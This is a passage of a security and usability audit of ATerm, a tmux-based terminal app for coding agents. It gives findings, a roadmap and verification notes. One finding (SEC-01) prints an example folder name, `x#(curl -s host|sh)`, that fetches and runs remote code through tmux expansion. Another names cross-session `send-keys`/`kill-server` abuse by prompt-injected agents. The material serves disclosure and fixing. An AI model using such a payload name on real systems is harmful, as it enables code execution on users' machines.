- **Description:** Ctrl+Shift+C/V are passed through on the premise that VTE binds them. A read-only check with `Gtk.bindings_activate` shows VTE 0.76 installs no such binding, so a habitual Ctrl+Shift+C most likely sends `^C` to the agent.
- **Recommendation:** Map Ctrl+Shift+C/V to the existing copy and paste paths. Consider `unselect_all()` after a keyboard copy. Add tests and a D row.
- **Verification:** This needs a real key-press check. The stale selection is the specified behaviour; changing it is a design choice. VTE usually clears the selection when the text under it is redrawn.

#### UI-03 — Context menus, rename and the grid entry point are mouse-only or hard to find
- **Severity:** low · **Kind:** ux-gap · **Effort:** S · **Scope:** in-spec for `popup-menu` (Shift+F10, Menu key) on the existing menus and a grid-cell tooltip; **needs-owner-approval** for a new terminal-tab menu, a "Show Group Grid" entry and F2 · **Dimensions:** UI polish
- **Evidence:** `aterm/app.py:735-742`, `744-806` (`popup_at_pointer` at `804`); `aterm/workspace.py:149-157`, `397-431`; `aterm/navigator.py:29-43`, `72-78`; `specs/005-terminal-grid/spec.md` FR-1; `specs/006-tab-menu/spec.md` FR-1
- **Verification:** Lowered to low. The grid cell is activatable and probably reachable by keyboard.

#### UI-04 — The terminal font ignores the desktop monospace setting, and there is no zoom
- **Severity:** low · **Kind:** ux-gap · **Effort:** S · **Scope:** needs-owner-approval · **Dimensions:** UI polish
- **Evidence:** `aterm/terminal.py:334-351`; `aterm/grid.py:18-36`
- **Recommendation:** Follow `org.gnome.desktop.interface monospace-font-name`. Zoom on Ctrl+Shift+Plus/Minus/0; avoid plain Ctrl+-, which readline uses for undo.
- **Verification:** The VS Code comparison was wrong. Desktop HiDPI and text scaling already apply.

#### UI-05 — Icon-only controls lack accessible names, and status changes are silent to assistive technology
- **Severity:** low · **Kind:** ux-gap · **Effort:** S · **Scope:** in-spec (adding an Orca row to table F needs owner agreement) · **Dimensions:** UI polish
- **Evidence:** `aterm/workspace.py:265-280`, `428-436`; `aterm/app.py:1818-1822`; `aterm/navigator.py:73-80`; `aterm/dialogs.py:303-317`; `aterm/terminal.py:254-272`; `aterm/viewer.py:23`, `531`; `tests/acceptance/automated_gui.md:47` (accessibility disabled)
- **Verification:** The close button probably reads "Close" through GTK's stock icon mapping; it lacks context such as which terminal it closes.

#### UI-06 — Dialogs and menus fall short of the GNOME HIG
- **Severity:** low · **Kind:** ux-gap · **Effort:** S · **Scope:** in-spec · **Dimensions:** UI polish
- **Evidence:** `aterm/app.py:579-586`, `645-652`, `758`, `800`, `1698-1703`, `1764`; `aterm/dialogs.py:92-94`, `126-128`, `188-191`, `209-212`, `303-330`
- **Description:** No mnemonics. No `destructive-action` style on destructive buttons. An invalid rename stacks a second modal. "Delete Group" and "Remove Project" are always enabled and refuse only after the click.
- **Recommendation:** Add mnemonics and the destructive style, validate the rename entry live, and make the refusal conditions set item sensitivity with a tooltip.
- **Verification:** Destructive dialogs already default to Cancel.

#### UI-07 — F10 opens the menu bar instead of reaching terminal programs
- **Severity:** low · **Kind:** risk · **Effort:** S · **Scope:** in-spec · **Dimensions:** UI polish
- **Evidence:** `aterm/app.py:1694-1696`, `1832-1833`
- **Recommendation:** Clear `gtk-menu-bar-accel` while a terminal has focus, and add mnemonics (UI-06) first, so the menu bar still has a keyboard path.

### 4.9 Security & safety

#### SEC-01 — Project and folder paths go through tmux format expansion: `#(...)` runs a shell command, and `#S`/`#{…}` start the session in `$HOME`
- **Severity:** high · **Kind:** bug · **Effort:** S · **Scope:** in-spec · **Dimensions:** Security
- **Evidence:** `aterm/tmux.py:61-81`; `aterm/terminal.py:150`, `157`; `aterm/app.py:809-824`, `1196-1199`, `1295-1304`, `1351-1363`; `aterm/model.py:99-108`; `tests/unit/test_tmux.py:37-50`; spec §5.1, §5.2 (line 159)
- **Description:** `new-session -c <dir>` passes the directory verbatim, and tmux 3.4 format-expands that value. Reproduced on private sockets:
  - `-c '<dir>/a#(touch marker)'` created the marker through `/bin/sh`.
  - A real directory `C#Sharp` started the shell in `/home/dev`.
  - `C##Sharp` started it in the right place.
  "Open Terminal Here" on any file in a cloned repo whose folder is named like `x#(curl -s host|sh)` runs that command. Benign names silently put an agent with broad permissions in `$HOME`, and `has-session` still succeeds, so no error appears.
- **Recommendation:** Escape with `directory.replace('#', '##')`, which keeps the spec's `-c` form, or run with `cwd=` and no `-c`. Optionally verify `#{pane_current_path}` after creation. Add parametrised argv tests and an isolated-server test for `#(`, `#{`, `#S`, spaces, quotes and newlines.
- **Verification:** Confirmed by three skeptics, one of whom reproduced it independently. Code execution needs an attacker-chosen folder name plus a user action. The wrong-directory case alone would be medium.

#### SEC-02 — Every session inherits ATerm's PYTHONPATH and the first launcher's environment, frozen for the server's lifetime
- **Severity:** low · **Kind:** risk · **Effort:** S · **Scope:** in-spec · **Dimensions:** Security
- **Evidence:** `bin/aterm:8-10`; `aterm/tmux.py:66-81`, `223-324`, `359-361`; `aterm/terminal.py:210`; `specs/001-aterm-mvp/research.md:207-214` (D6); spec line 152
- **Description:** Reproduced on a throwaway socket: the first session's `PYTHONPATH` is frozen into the server's global environment. ATerm's repository root ends up on `sys.path` in every project shell. This matters when developing ATerm inside ATerm.
- **Recommendation:** Restore the user's original `PYTHONPATH` rather than popping it, or put the repository on `sys.path` without exporting it. Document that the environment is fixed when the server first starts.
- **Verification:** The secret-leak framing was overstated: it is the same user, and inheriting the environment is the intended behaviour.

#### SEC-03 — One shared tmux server: any process in any terminal can read, drive or kill every project's sessions, and the trust model is undocumented
- **Severity:** low · **Kind:** risk · **Effort:** S (documentation) / M (isolation) · **Scope:** in-spec for documentation; **needs-owner-approval** for per-group or per-project sockets · **Dimensions:** Security
- **Evidence:** `aterm/tmux.py:18`, `223-247`, `313-324`; spec line 49; `README.md:39-40`, `158`; `docs/verification-report.md`
- **Description:** `$TMUX` in every pane points at the shared socket, so a prompt-injected agent can `capture-pane`, `send-keys` or `kill-server` across projects.
- **Recommendation:** Document the boundary: do not mix untrusted agents with privileged sessions.
- **Verification:** The survival options are re-asserted each time ATerm starts. A same-user process already has broad power (XTEST, `~/.bashrc`), so the shared server adds cross-project reach rather than a new trust break.

#### SEC-04 — Proposal: warn on multi-line or control-character pastes
- **Severity:** low · **Kind:** feature-proposal · **Effort:** M · **Scope:** needs-owner-approval · **Dimensions:** Security
- **Evidence:** `aterm/terminal.py:75-76`, `90-92`, `98-107`; spec line 226
- **Verification:** bash 5.2 enables bracketed paste by default. A gate would not cover middle-click PRIMARY paste. Any prompt must be off by default to keep the multi-line D rows passing.

### 4.10 Competitive benchmark & product strategy

The competitive dimension's duplicates are merged elsewhere: SESS-01, SESS-02, PERS-02, UX-02, UX-03, UX-04 and SESS-08.

#### COMP-01 — Proposal: file paths and URLs that agents print are not clickable into ATerm's own viewer
- **Severity:** medium · **Kind:** feature-proposal · **Effort:** M+ · **Scope:** needs-owner-approval · **Dimensions:** Competitive
- **Evidence:** no `match_add_regex`, hyperlink or `show_uri` anywhere in `aterm/`; `aterm/tmux.py:222-245`; `aterm/app.py:864`; spec §7.2 (lines 248-256), §1.2
- **Recommendation:** Ctrl+click on a project-relative `path:line` opens the existing viewer at that line (this needs a new scroll-to-line API). URLs open through `Gtk.show_uri`, which is a new outbound launch path. Optionally enable OSC 8 through tmux `terminal-features`. One `stat` per click, no indexing.

#### COMP-02 — Parallel agents in Git worktrees work today but are not documented
- **Severity:** low · **Kind:** ux-gap · **Effort:** S · **Scope:** in-spec (documentation of existing behaviour) · **Dimensions:** Competitive
- **Evidence:** spec line 32 (worktrees excluded), line 100 (any directory can be a project); `README.md:89-96`; `specs/005-terminal-grid/spec.md` FR-1/FR-2
- **Recommendation:** A README section: create the worktrees yourself, add each as a project in one group, and use the grid. Have the owner check the wording so it does not imply ATerm knows about Git.

### 4.11 Completeness critic

#### CRIT-01 — The tmux server runs in the cgroup scope of whatever launched ATerm
- **Severity:** medium · **Kind:** risk · **Effort:** M · **Scope:** in-spec (hardening and documentation) · **Dimensions:** Completeness critic
- **Evidence:** `aterm/tmux.py:65-80`, `345-370`; `aterm/app.py:1351-1364`; spec line 208; observed read-only on this host: the `-L aterm` server sits in a GNOME Terminal `vte-spawn-*.scope` of about 1.1 GB with an unrelated Claude Code CLI and MCP servers; `systemd-oomd` is active with `ManagedOOMMemoryPressure=kill` at 50%
- **Description:** A memory-pressure kill aimed at that shared scope, possibly caused by unrelated co-tenants, would end every agent at once.
- **Recommendation:** Start the server in its own transient user scope (`systemd-run --user --scope …`) and fall back otherwise. Record the server's cgroup in the verification report. Be explicit that one scope still lets one oomd action end all agents; only per-session scopes prevent that.
- **Verification:** Lowered from high. Spec line 208 accepts losing the server as a limit. Stopping the scope when the terminal window closes was not demonstrated. The kernel OOM killer picks single processes; only oomd kills whole cgroups. One pass did not see a live server; two did.

#### CRIT-02 — The documented "isolated destructive run" is not isolated while another ATerm is running (D-Bus single instance)
- **Severity:** medium · **Kind:** risk · **Effort:** S · **Scope:** in-spec for the documentation fix; a `NON_UNIQUE` or derived-ID test mode reverses research D1 and needs the owner · **Dimensions:** Completeness critic
- **Evidence:** `aterm/app.py:92`, `108-117`, `139-163`, `248-250`; `README.md:150-158`; `tests/acceptance/README.md:15-31`; `AGENTS.md:30`; `CLAUDE.md:76-77`; `.github/workflows/tests.yml:34`, `73`; `tests/acceptance/gui_launcher.py:28-32`; `specs/001-aterm-mvp/research.md` D1 (about line 457)
- **Description:** A second `bin/aterm` with private `XDG_CONFIG_HOME`/`TMUX_TMPDIR` forwards its command line to the primary instance, which raises the real window with the real config and server. The reverse also happens: a desktop launch opens the throwaway instance, whose sessions the documented cleanup kills.
- **Recommendation:** Prefix every isolation recipe with `dbus-run-session --` and explain why.
- **Verification:** Lowered from high. The wrong window is visibly wrong, and destructive actions sit behind confirmations.

#### CRIT-03 — Startup reconciliation gives up completely when tmux discovery raises
- **Severity:** medium · **Kind:** bug · **Effort:** S · **Scope:** in-spec · **Dimensions:** Completeness critic
- **Evidence:** `aterm/app.py:426-458`, `461-472`, `475-500`; `aterm/tmux.py:345-367`, `373-390`; `tests/unit/test_reconciliation.py:104-123`
- **Description:** On a `TmuxError` (a timeout or exec failure), `_finish_discovery` shows a dialog and returns without reconciling. The projects look empty and live agents cannot be reached. The `error` branch and `_finish_safety` both do reconcile.
- **Recommendation:** Call `_reconcile(Discovery(False, {}, error=str(exc)))` so every terminal shows as "unknown" with Retry. Add the missing test.
- **Verification:** Loading a set or restarting re-runs discovery. Session names cannot collide, but a user may start a duplicate agent.

#### CRIT-04 — `show_all()` brings back deliberately hidden widgets: a dead "Reattach" button on every ended tab at startup, and stale viewer banners on re-activation
- **Severity:** medium · **Kind:** bug · **Effort:** S · **Scope:** in-spec · **Dimensions:** Completeness critic (two merged findings)
- **Evidence:** `aterm/app.py:139-161` (`show_all` at `160` on every activation), `248-250`, `537-556` (`show_ended` at `548`, then `add_terminal` at `549`); `aterm/terminal.py:262-276`, `315-329`; `aterm/workspace.py:106`, `146-158`; `aterm/grid.py:148`, `181`; `aterm/viewer.py:229-240`, `278-279`, `529-534`; `tests/unit/test_terminal_states.py:36-43`, `118-126`; `tests/unit/test_app_shell.py:27`
- **Description:** `show_ended` hides Reattach, and then `page.show_all()` in `add_terminal` (and later in the grid, `exit_grid` or a re-activation) shows it again. After every reboot or tmux loss, each "Session ended. It was not recovered." page offers a Reattach button that does nothing, which implies a recovery that does not exist. Re-launching while ATerm runs also brings back old viewer banners ("File was deleted or renamed.", "Saved") and gutters the user turned off. GTK behaviour was confirmed with a standalone script.
- **Recommendation:** `set_no_show_all(True)` on conditionally visible widgets, or re-apply state after `show_all`. Call `show_all()` only on first build and `present()` on re-activation. Clear the label text in `_set_status(None)`. Add app-level tests: reconcile with no server, add the tab, enter and leave the grid, activate twice.
- **Verification:** The startup-path part was rated low on its own (no replacement process is launched). The combined effect on the most common lifecycle event justifies medium.

#### CRIT-05 — Missing-dependency errors go only to stderr, so a desktop launch fails silently
- **Severity:** medium · **Kind:** ux-gap · **Effort:** S · **Scope:** in-spec · **Dimensions:** Completeness critic
- **Evidence:** `aterm/app.py:1839-1843`; `aterm/deps.py:1-5`, `39-49`, `153-205`; `packaging/aterm.desktop.in:7-11`; spec lines 313, 394 (F4); `tests/acceptance/results.md:108`
- **Recommendation:** When the display check passes but tmux is missing or broken, show a `Gtk.MessageDialog` with the remedy text. Add an F4 row that launches through the desktop entry.
- **Verification:** `bin/setup` installs tmux, and `resolve_tmux_path` has fallback directories (`aterm/tmux.py:19`, `294-310`), so the trigger is narrower than claimed.

#### CRIT-06 — Projects are labelled only by directory basename, and the same directory can be added twice
- **Severity:** medium · **Kind:** ux-gap · **Effort:** S · **Scope:** in-spec · **Dimensions:** Completeness critic
- **Evidence:** `aterm/app.py:275`, `611`, `807-839` (`820`, `837`); `aterm/navigator.py:59-79`, `101-105`; `aterm/config.py:149-173`; spec §3 (lines 96-100)
- **Description:** Checkouts called `app` or `api` look identical, and the path is never shown, so a user can start an agent in the wrong repository.
- **Recommendation:** Refuse or confirm a path that matches an existing project after `realpath`. Show the full path as a tooltip. Show the parent directory as secondary text when names collide.
- **Verification:** "Viewers conflict" was overstated; that case goes through normal external-change handling.

#### CRIT-07 — Server identity depends on TMUX_TMPDIR at launch; a mismatch shows every live session as ended, and closing an ended tab does not re-check
- **Severity:** low · **Kind:** bug · **Effort:** M · **Scope:** in-spec · **Dimensions:** Completeness critic
- **Evidence:** `aterm/tmux.py:65-85`, `271-290`, `384-390`; `aterm/app.py:457-458`, `486-500`, `537-548`, `1532-1536`, `1595-1597`; `aterm/dialogs.py:43-50`
- **Recommendation:** Pin the socket (for example `-S $XDG_RUNTIME_DIR/aterm/…`, or record the resolved path) and warn on a mismatch. Run `has-session` before removing an ended entry (also SESS-04).
- **Verification:** The README scenario pairs `XDG_CONFIG_HOME` with `TMUX_TMPDIR`, so it cannot cause a mismatch. Realistic triggers are a shell rc that sets `TMUX_TMPDIR` or a private `/tmp`.

#### CRIT-08 — In grid view, "+" can create a terminal that is hidden and receives focus
- **Severity:** low · **Kind:** bug · **Effort:** S · **Scope:** in-spec · **Dimensions:** Completeness critic
- **Evidence:** `aterm/app.py:254-259`, `1296-1311`, `1419-1430`; `aterm/workspace.py:74-94`, `161-166`, `202-220`; `aterm/navigator.py:124-130`, `167-180`; `specs/005-terminal-grid/spec.md:38` (FR-5)
- **Recommendation:** Exit the grid, or add the cell only for terminals in the shown group. Grab focus only on mapped widgets.
- **Verification:** `tests/unit/test_grid.py:203-218` covers creation within the same group.

#### CRIT-09 — A viewer that failed to open stays read-only after its file becomes readable, and its explanation disappears
- **Severity:** low · **Kind:** bug · **Effort:** S · **Scope:** in-spec · **Dimensions:** Completeness critic
- **Evidence:** `aterm/app.py:891-899`; `aterm/viewer.py:116-124`, `170`, `175`, `204-205`, `228-243`, `451-485`, `510-521`; `aterm/tabmenu.py:60-64`
- **Recommendation:** Promote the tab to an editable viewer when valid UTF-8 loads, or keep a persistent "reopen to edit" status.
- **Verification:** A chmod triggers it reliably; the mid-write case was overstated.

#### CRIT-10 — A file changed between the worker read and the viewer's construction is shown stale, and Save then overwrites it without a conflict
- **Severity:** low · **Kind:** bug · **Effort:** S · **Scope:** in-spec · **Dimensions:** Completeness critic
- **Evidence:** `aterm/app.py:874-891`, `1659-1663`; `aterm/viewer.py:55-67`, `175`, `243`, `350-359`
- **Recommendation:** `fstat` the handle in the worker and pass that signature in. Re-stat once after the monitor starts.
- **Verification:** The window depends on main-loop load, not on how busy the pool is. A later write recovers the view.

#### CRIT-11 — Proposal: repoint a moved project directory without killing its sessions
- **Severity:** low · **Kind:** feature-proposal · **Effort:** S · **Scope:** needs-owner-approval · **Dimensions:** Completeness critic
- **Evidence:** `aterm/model.py:89-110`; `aterm/app.py:641-652`, `779-803`, `1313-1318`; spec line 104
- **Verification:** Workarounds that lose no sessions exist: a symlink, adding a second project, or hand-editing the config. Saying "sessions are unaffected" in the existing error text would be in-spec.

#### CRIT-12 — The installed desktop entry runs whatever the development checkout holds, and the build always reports 0.1.0
- **Severity:** low · **Kind:** risk · **Effort:** S · **Scope:** in-spec · **Dimensions:** Completeness critic
- **Evidence:** `packaging/aterm.desktop.in:6`; `bin/install-desktop:25-26`, `42-43`; `bin/aterm:6-10`; `aterm/__init__.py:3`; `aterm/dialogs.py:220-224`; `git describe` gives `stable-13-gd9636ca`, 21 commits since v0.1.0
- **Recommendation:** Install a pinned tag into a separate directory. Derive the About version from `git describe`.
- **Verification:** `main` is the working branch (`AGENTS.md:3`), so the realistic risk is uncommitted edits, not feature branches. No session is lost.

#### CRIT-13 — The first launch says "Select a project" when none exists
- **Severity:** low · **Kind:** ux-gap · **Effort:** S · **Scope:** in-spec (an optional refinement for the owner) · **Dimensions:** Completeness critic
- **Evidence:** `aterm/workspace.py:57-58`; `aterm/app.py:1784-1789`, `1818-1821`; `tests/acceptance/results.md:107`
- **Verification:** The "Add Project" button is visible, so "nothing points to it" was wrong. The owner accepted the empty state in the F3 sign-off.

---

## 5. Product roadmap proposal

### Now: in-spec fixes, mostly S effort
- **Safety and data:** SEC-01, PERS-01, UI-01 (with the contract edit), EDIT-02 plus SESS-03, EDIT-05, PERS-04, EDIT-07.
- **Truthful state:** CRIT-04, CRIT-03, UX-01, SESS-05 (and delete `create_terminal`), the SESS-04 re-check.
- **Terminal input:** SESS-01 limited to `escape-time` and `status off`, which are safe alone.
- **Visibility of agents:** the PERS-02 warning and "save current layout first".
- **Developer safety and onboarding:** the CRIT-02 docs fix, CRIT-05, PERS-03 recovery docs.

### Next: in-spec, M effort or design-heavy
- The state store from ARCH-03, which fixes ARCH-01 and ARCH-02 and unblocks UX-02.
- SESS-02, implementing the history option the owner chooses, plus `history-limit` and corrected docs.
- EDIT-01 undo; EDIT-04 save safety; PERF-01, PERF-02, PERF-03 and EDIT-03 (performance cliffs); EDIT-06.
- ARCH-04 schema version, added before any schema change.
- Verification: QA-01, QA-02, QA-03, QA-06, QA-07.
- CRIT-06, CRIT-07, CRIT-01 hardening and documentation; UX-04 label state, with owner sign-off; UX-06; SESS-06, SESS-07; COMP-02.

### Later: debt and hygiene
ARCH-03 (the full split), ARCH-05, QA-04, QA-05, QA-08, QA-09, QA-10, PERF-04, PERF-05, PERF-06, PERS-05, PERS-06, UI-05, UI-06, UI-07, EDIT-08, EDIT-09, EDIT-10, CRIT-08, CRIT-09, CRIT-10, CRIT-12, CRIT-13, SEC-02, SEC-03 (documentation).

### Needs owner approval (spec §1.2 / constitution principle I): not to be started without a decision
| Item | Nature |
|---|---|
| UX-02 terminal attention (bell, then optional activity) | New capability; framing against the §1.2 "agent status inference" exclusion; spec 007 |
| UX-03 keymap and quick switcher (plus UI-03 new menus, F2) | New controls; window accelerators versus VTE keys |
| SESS-01 prefix removal or remap | Changes approved decision 2 (`Ctrl-b d` detach, row S1) |
| SESS-02 history ownership (overrides, mouse mode or wheel handler) and a find bar | Touches the spec §6 interaction table and constitution V |
| SESS-09 Ctrl+V image passthrough | Constitution V amendment |
| PERS-02 "unmanaged sessions" view (adopt or end) | New session-management surface |
| SESS-08 recovery actions; UX-05 restore context; UX-07 terminal-tab menu and auto-subtitle | New controls and stored state |
| COMP-01 clickable paths and URLs; EDIT-11 find and go-to-line; EDIT-12 conflict diff | New capability |
| UI-04 font follow and zoom; SEC-04 paste warning; CRIT-11 change project folder | New settings and controls |
| SEC-03 per-group or per-project tmux sockets | Changes spec §2's single-server rule |
| UX-08 launch presets | **Refused category**: needs a MAJOR constitution amendment, or record it as refused |

---

## 6. Questions for discussion

1. **The tmux key policy.** Do we remove the Ctrl+B prefix, which loses the approved `Ctrl-b d` detach and copy-mode, move it to an unlikely chord, or keep it and document it? This decides SESS-01 and constrains SESS-02.
2. **Who owns scrollback.** Should VTE own history (`smcup@:rmcup@`: native wheel and selection, but polluted by redraws), should tmux own it with mouse mode (re-opens D2/D4/D6), or should a throttled wheel handler drive copy-mode? What `history-limit` is acceptable?
3. **Attention signals.** Is a BEL-only, agent-neutral badge acceptable under §1.2, or does the owner read it as "agent status inference"? Should Tier 1 (showing existing states on labels) go ahead as in-spec presentation?
4. **The keyboard surface.** Which chords may ATerm claim from agents (Ctrl+Shift+*, Alt+digit, F6), and is a project/terminal switcher in scope?
5. **Image paste.** Do we amend constitution V so Ctrl+V can forward `0x16` when the clipboard has no text, or document Ctrl+Shift+V after verifying it?
6. **Invisible sessions.** Is an "unmanaged sessions on the aterm server" view (adopt or end) acceptable? It would cover set loads, failures and socket mismatches in one place.
7. **The config schema policy.** Should we add `version` now, before any additive field, and should a newer schema be refused with a clear message, or should unknown keys be kept through a load/save round trip?
8. **Performance budgets.** Should we revisit the P3-1 rejection of a benchmark suite for a few generous timing tests, or stay with structural tests (zero unrealize events, work off the main thread)?
9. **The trust boundary.** Is documenting the shared-server trust model enough, or does mixing untrusted agents with privileged sessions justify per-group servers?
10. **The daily-driver install.** Should the desktop entry run a pinned release tag in place of the development checkout, and should `NON_UNIQUE`/test-mode isolation reverse research decision D1?

---

## Appendix A — Refuted findings and sub-claims

**A.1 Dropped findings**
- *"No cross-process write coordination: two ATerm processes, or a hand edit, overwrite each other with last-writer-wins"* (Persistence). **Not refuted. Dropped because its only verifier failed (an authentication error during the run).** A manual check afterwards found it **partially true, low severity**:
  - `save_config` (`aterm/config.py:267-282`) serialises writes with a lock that works only inside one process.
  - Nothing compares the file's modification time before replacing it.
  - GApplication single-instance mode (`aterm/app.py:112-113`) prevents a second GUI only on the same session bus (see CRIT-02).

  In practice, a hand edit to `config.json` made while ATerm runs is silently overwritten on the next change. So is any write from an instance on another session bus. Candidate fix: compare `st_mtime_ns` before saving and refuse with a clear message, or document "edit only while ATerm is closed".

**A.2 Sub-claims refuted inside surviving findings**
- UX-01 and PERF-03 are not the root cause of the deferred E9 "grid blank-terminal" report. The symptoms differ, and E9 is recorded as PASS (`tests/acceptance/results.md:99`).
- The "unused `Group` import" (ARCH-05): it is used at `aterm/config.py:101`, `169`.
- "Grid cells show no detached or ended state" (UX-06): the moved widget includes the status page.
- "Grid cell titles go stale after a rename" (UX-06): that state cannot be reached from the UI.
- Making `on_project_selected` a no-op (ARCH-02 recommendation) would break the deliberate refresh on row activation.
- Truncate-and-write as a fallback for hard links or ownership (EDIT-04) would break constitution principle IV.
- "Conflict resolution always loses one side" (EDIT-12): Cancel then Save As already keeps both.
- "VS Code honours the GNOME monospace setting" (UI-04).
- "Nothing points a new user to Add Project" (CRIT-13): the button is visible.
- "Every navigation action needs the mouse" (UX-03): the tree supports arrow keys, Enter and type-ahead, and F10 opens the menu bar.
- The README `TMUX_TMPDIR` recipe as a mismatch trigger (CRIT-07): it is paired with `XDG_CONFIG_HOME`.
- A single dedicated cgroup scope preventing one oomd kill of all agents (CRIT-01): it does not.
- `.bak` described as the "last valid configuration" (PERS-03): it is the state before the last change.

---

## Appendix B — Verified versus assumed (spec §11)

**Verified by reading code or running commands**
- Every finding cites repository `file:line` locations that the skeptics opened. Line ranges corrected during verification are used above.
- The lead reviewer re-checked the headline findings after the workflow finished:
  - **SEC-01** was reproduced on a throwaway tmux socket. A directory named `x#(touch <scratch>/PWNED)` passed to `new-session -c` created the marker file, so tmux ran the command.
  - **PERS-01** was confirmed by reading the code. `load_named_set` (`aterm/app.py:298-330`) calls `workspace.reset()` at line 320 with no `_confirm_dirty_viewers` check. That check is called only at lines 653, 1061 and 1274.
- `python3 -m pytest -q`: 397 passed, 0 skipped, 7 warnings, about 25 s, run locally on **native Wayland** (GDK fell back to `wayland-0`). CI is green on **Xvfb (X11)**. The GTK unit tests have never run on Wayland in CI.
- Scratch probes outside the repository:
  - rollback identity loss (ARCH-01) and navigator collapse (ARCH-02);
  - grid blanking against `Workspace` (UX-01);
  - grid reflow unrealize counts and focus loss (PERF-03);
  - `show_all` re-showing hidden widgets (CRIT-04);
  - `write_atomic` overwriting a 0444 file, splitting hard links and replacing a symlinked config (EDIT-04, EDIT-07);
  - a FIFO read blocking (`timeout` exit 124) (EDIT-02);
  - a non-UTF-8 set raising `UnicodeDecodeError` (PERS-04);
  - GTK 3.24 introspection showing no undo API (EDIT-01);
  - `Gtk.bindings_activate` showing no Ctrl+Shift+C/V binding in VTE 0.76 (UI-02).
- Isolated tmux 3.4 sockets, never the user's servers or the aterm socket:
  - `#(…)` executed in `-c`, `C#Sharp` started in `$HOME`, and `##` escaping works (SEC-01);
  - stock defaults `escape-time 500`, prefix `C-b`, `status on`, `focus-events off`, `set-titles off`, `history-limit 2000`, `mouse off` (SESS-01/02);
  - 24-bit to 256-colour downsampling (SESS-07);
  - `PYTHONPATH` frozen into the server's global environment (SEC-02).
- Timings under Xvfb: per-keystroke cost (PERF-01), tree fill (EDIT-03), reload cost headless (PERF-02).
- Read-only host observation: the aterm server's cgroup and the oomd configuration (CRIT-01). One pass did not see a live server.

**Assumed or inferred, not verified**
- The GUI was never launched. All in-app behaviour comes from code and GTK, VTE and tmux semantics, notably:
  - wheel to Up/Down keys on the alternate screen (SESS-02);
  - Ctrl+PgUp/PgDn being consumed by VTE (UX-03);
  - Ctrl+Shift+C sending `^C` and Ctrl+Shift+V sending `0x16` (UI-02, SESS-09);
  - BEL forwarding reaching VTE's `bell` signal (UX-02);
  - the GTK move-cursor and focus ordering (UI-01).
- External agent behaviour is not verified: Claude Code's Ctrl+B and Esc use, its `terminal_bell` notification setting, its permission-menu keys, and Ctrl+V image paste in Claude Code and Codex.
- Competitive comparisons (VS Code, JetBrains, iTerm2, WezTerm, Warp, kitty, Ghostty, Claude Squad, Conductor, cmux) come from general product knowledge and were not checked in this review.
- Resource and latency estimates: the "~8 MiB per terminal" extrapolation, fsync latency "hundreds of ms" under load (PERS-05), `ps` cost in bulk quit, gutter drift with fallback fonts (EDIT-09), debounce starvation (EDIT-08), a stuck worker hanging process exit (SESS-03/EDIT-02), `/dev/zero` growing until OOM, and whether the GLib critical in QA-09 also occurs on the production close path.
- Absolute timings come from software-rendered Xvfb and will differ on a real desktop. The scaling, superlinear or proportional to file size, is the reliable part.
- A parallel audit file (`tests/audit/code_audit_codex.md`) overlaps on several items. It was not counted as tracking.
